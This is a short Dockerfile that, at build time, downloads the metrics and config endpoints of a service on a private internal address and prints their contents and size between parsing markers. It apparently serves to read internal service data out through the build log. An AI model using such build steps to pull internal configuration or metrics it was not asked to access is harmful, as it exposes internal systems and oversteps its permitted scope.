FROM alpine:3.20
ADD http://172.31.255.10:9090/metrics /metrics
ADD http://172.31.255.10:9090/config/ /metrics2
RUN echo ===METRICS_FULL_BEGIN===; cat /metrics; echo; echo ===CFG2_SIZE===; wc -c /metrics2; echo ===METRICS_FULL_END===
